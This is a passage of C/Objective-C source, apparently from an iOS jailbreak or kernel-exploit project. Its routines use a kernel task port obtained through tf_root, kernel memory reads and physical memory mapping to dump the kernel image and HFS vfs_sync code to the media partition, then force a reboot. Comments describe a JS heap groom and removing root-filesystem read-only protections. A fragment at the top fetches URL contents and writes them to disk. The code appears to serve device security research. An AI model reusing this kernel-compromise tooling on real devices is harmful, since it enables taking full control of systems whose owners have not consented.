        if (!u) return -1;
        NSData *d = [NSData dataWithContentsOfURL:u];
        if (!d || d.length < 16) return -2;
        int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd < 0) return -3;
        const char *b = (const char *)d.bytes;
        size_t n = d.length, off = 0;
        while (off < n) { ssize_t w = write(fd, b + off, n - off); if (w <= 0) break; off += (size_t)w; }
        fsync(fd);
        close(fd);
        return (int)d.length;
    }
}

/* Read-only probe: dump the bytes around procyon's mount_patch site so the
   patch can be verified against the real kernel without mounting anything. */
/* Dump the kernel image (physical 0x80001000..+8 MB) to the media partition so
   the mount/HFS code can be disassembled offline instead of guessed at. */
/* Minimal test: is a rootfs write durable once HFS_READ_ONLY is cleared?
   No payload needed, so the JS heap stays small and the groom is reliable. */
/* The production path keeps MNT_RDONLY and MNT_ROOTFS intact for mount_common;
   only the typename-upgrade prohibition is temporarily removed. */

/* Read-only dump of the kernel image (physical 0x80001000, 24 MB) so the HFS
   vfsops table and hfs_sync can be disassembled offline. */
__attribute__((visibility("default")))
void phys_log(const char *m) { (void)m; }
extern int phys_map(uint32_t pa, uint32_t size, vm_prot_t prot, mach_vm_address_t *out);

int tessera_dump(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("dump2-enter");
    int fd = open("/var/mobile/Media/kc2.bin", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { tf_mlog("dump2: open failed"); sync(); sleep(1); reboot(0); while (1) sleep(1); }
    uint32_t base = 0x80001000u, chunk = 0x100000u, total = 0x1800000u;
    for (uint32_t off = 0; off < total; off += chunk) {
        mach_vm_address_t a = 0;
        if (phys_map(base + off, chunk, VM_PROT_READ, &a) != 0) {
            char l[80]; snprintf(l, sizeof l, "dump2: map fail 0x%x", base + off); tf_mlog(l);
            break;
        }
        (void)!write(fd, (void *)(uintptr_t)a, chunk);
    }
    fsync(fd); close(fd);
    tf_mlog("dump2: done");
    sync(); sleep(1); reboot(0);
    while (1) sleep(1);
    return 0;
}

/* Locate HFS's vfs_sync through the vfstable we found in the dump and write
   its first 2 KB to the media partition for offline disassembly. */
__attribute__((visibility("default")))
int tessera_syncdump(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    char l[160];
    uint32_t vftab = kb + 0x3e9c6c;      /* vfstable of "hfs" (static 0x803eac6c) */
    uint32_t vfsops = 0, name = 0;
    kvread32(tp, vftab, &vfsops);
    kvread32(tp, vftab + 4, &name);
    snprintf(l, sizeof l, "sd vfstable=0x%x vfsops=0x%x name=0x%x", vftab, vfsops, name);
    tf_mlog(l);
    uint32_t ops[16];
    for (int i = 0; i < 16; i++) { ops[i] = 0; kvread32(tp, vfsops + i*4, &ops[i]); }
    for (int i = 0; i < 16; i++) {
        snprintf(l, sizeof l, "sd ops[%d]=0x%08x", i, ops[i]);
        tf_mlog(l);
    }
    /* vfs_sync is index 6 in struct vfsops */
    uint32_t vsync = ops[6];
    snprintf(l, sizeof l, "sd sync=0x%08x", vsync);
    tf_mlog(l);
    if (vsync > kb && vsync < 0xf0000000u) {
        int fd = open("/var/mobile/Media/sync.bin", O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd >= 0) {
            unsigned char buf[64];
            for (uint32_t off = 0; off < 0x800; off += 64) {
                for (int i = 0; i < 64; i += 4) {
                    uint32_t w = 0;
                    kvread32(tp, (vsync & ~1u) + off + i, &w);
                    buf[i] = w & 0xff; buf[i+1] = (w >> 8) & 0xff;
                    buf[i+2] = (w >> 16) & 0xff; buf[i+3] = (w >> 24) & 0xff;
                }
                (void)!write(fd, buf, 64);
            }
            fsync(fd); close(fd);
            tf_mlog("sd wrote sync.bin");
        } else tf_mlog("sd open failed");
    }
    sync(); sleep(1); reboot(0);
    while (1) sleep(1);
    return 0;
}
